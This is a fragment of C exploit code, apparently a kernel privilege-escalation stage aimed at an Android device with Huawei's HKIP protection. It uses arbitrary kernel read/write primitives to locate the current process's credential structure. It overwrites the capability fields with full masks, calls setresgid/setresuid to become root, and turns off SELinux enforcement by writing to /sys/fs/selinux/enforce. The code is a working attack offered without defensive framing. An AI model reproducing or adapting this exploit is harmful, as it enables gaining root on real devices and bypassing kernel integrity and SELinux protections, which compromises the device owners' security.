        /* ---------- 阶段 6 v4：原地改 cred（E/B 满、P/I=0）→ setresgid/setresuid（合法 commit_creds → HKIP hvc 注册） ---------- */
        int uid0 = 0;
        {
          pin_to_core(0);
          uint64_t off0 = 0;
          ssize_t o1 = noh_kread(hfd, (uintptr_t)(g_text + OFF_PER_CPU_OFFSET), &off0, 8);
          uint64_t eta = g_text + OFF_ENTRY_TASK + off0;
          uint64_t taskp = 0, taskp2 = 0;
          ssize_t o2 = noh_kread(hfd, (uintptr_t)eta, &taskp, 8);
          ssize_t o3 = noh_kread(hfd, (uintptr_t)eta, &taskp2, 8);
          int mypid = (int)getpid();
          LOG("[*] stage6: per_cpu_off0=%016llx task=%016llx/%016llx pid=%d (kread %zd/%zd/%zd)",
              (unsigned long long)off0, (unsigned long long)taskp,
              (unsigned long long)taskp2, mypid, o1, o2, o3);
          if (!(o2 == 8 && taskp == taskp2 && taskp >= 0xffffffc000000000ULL && mypid > 0 && mypid < 0x8000)) {
            LOG("[-] stage6: bad task ptr");
            return 27;
          }
          uint64_t credp = 0;
          ssize_t c0 = noh_kread(hfd, (uintptr_t)(taskp + OFF_TASK_CRED), &credp, 8);
          uint32_t pid_at = 0;
          noh_kread(hfd, (uintptr_t)(taskp + 0x7b0), &pid_at, 4);
          LOG("[*] stage6: task->cred=%016llx (kread=%zd) task->pid=%u",
              (unsigned long long)credp, c0, (unsigned)pid_at);
          if (c0 != 8 || credp < 0xffffffc000000000ULL) { LOG("[-] stage6: bad cred ptr"); return 28; }
          uint64_t cf[24];
          memset(cf, 0, sizeof(cf));
          ssize_t c1 = noh_kread(hfd, (uintptr_t)credp, cf, 192);
          LOG("[*] stage6: cred kread=%zd usage=%u uid=%u gid=%u euid=%u egid=%u fsuid=%u inh=%016llx perm=%016llx eff=%016llx bset=%016llx amb=%016llx sec=%016llx user_ns=%016llx",
              c1, (unsigned)(cf[0] & 0xffffffffULL), (unsigned)((cf[0] >> 32) & 0xffffffffULL),
              (unsigned)(cf[1] & 0xffffffffULL), (unsigned)((cf[3] >> 32) & 0xffffffffULL),
              (unsigned)((cf[3] >> 32) & 0xffffffffULL), (unsigned)((cf[4] >> 32) & 0xffffffffULL),
              (unsigned long long)cf[5], (unsigned long long)cf[6], (unsigned long long)cf[7],
              (unsigned long long)cf[8], (unsigned long long)cf[9],
              (unsigned long long)cf[15], (unsigned long long)cf[17]);
          uint64_t full_caps = 0x7fffffffffULL;
          errno = 0;
          ssize_t we = noh_kwrite(hfd, (uintptr_t)(credp + 0x38), &full_caps, 8);
          int we_e = errno;
          errno = 0;
          ssize_t wb = noh_kwrite(hfd, (uintptr_t)(credp + 0x40), &full_caps, 8);
          int wb_e = errno;
          uint64_t back[6];
          memset(back, 0, sizeof(back));
          noh_kread(hfd, (uintptr_t)(credp + 0x28), back, 48);
          LOG("[*] stage6: patch E/B ret=%zd(e%d)/%zd(e%d) back: inh=%016llx perm=%016llx eff=%016llx bset=%016llx",
              we, we_e, wb, wb_e, (unsigned long long)back[0], (unsigned long long)back[1],
              (unsigned long long)back[2], (unsigned long long)back[3]);
          errno = 0;
          long rg = syscall(SYS_setresgid, 0, 0, 0);
          int eg = errno;
          LOG("[*] stage6: setresgid(0,0,0) ret=%ld errno=%d -> gid=%u egid=%u",
              rg, eg, (unsigned)getgid(), (unsigned)getegid());
          if (rg != 0) { LOG("[-] stage6: setresgid failed"); return 100 + (eg > 30 ? 30 : eg); }
          errno = 0;
          long ru = syscall(SYS_setresuid, 0, 0, 0);
          int eu = errno;
          LOG("[*] stage6: setresuid(0,0,0) ret=%ld errno=%d -> uid=%u euid=%u",
              ru, eu, (unsigned)getuid(), (unsigned)geteuid());
          if (ru != 0) return 140 + (eu > 30 ? 30 : eu);
          {
            uint8_t ub = 0, gb = 0;
            noh_kread(hfd, (uintptr_t)(g_text + OFF_HKIP_UID_BITS + (unsigned)(mypid >> 3)), &ub, 1);
            noh_kread(hfd, (uintptr_t)(g_text + OFF_HKIP_GID_BITS + (unsigned)(mypid >> 3)), &gb, 1);
            LOG("[*] stage6: hkip bits uid=%02x gid=%02x (mask=%02x)",
                (unsigned)ub, (unsigned)gb, (unsigned)(1u << (mypid & 7)));
          }
          if (getuid() == 0 && geteuid() == 0) {
            uid0 = 1;
            int efd = open("/sys/fs/selinux/enforce", O_WRONLY|O_CLOEXEC);
            ssize_t ew = -1; int e_we = 0;
            if (efd >= 0) { errno = 0; ew = write(efd, "0\n", 2); e_we = errno; close(efd); }
            LOG("[*] stage6: setenforce open=%d write=%zd(errno=%d)", efd, ew, e_we);
            int pf = open("/data/local/tmp/stage6_proof.txt", O_CREAT|O_WRONLY|O_TRUNC|O_CLOEXEC, 0644);
            if (pf >= 0) {
              const char *m = "uid0 stage6 v4\n";
              ssize_t w = write(pf, m, strlen(m)); (void)w;
              close(pf);
            }
            struct stat st;
            if (stat("/data/local/tmp/stage6_proof.txt", &st) == 0)
              LOG("[*] stage6: proof file uid=%u", (unsigned)st.st_uid);
            LOG("[+] stage6: UID=0 OK");
            return 0;
          }
          return 175;
        }
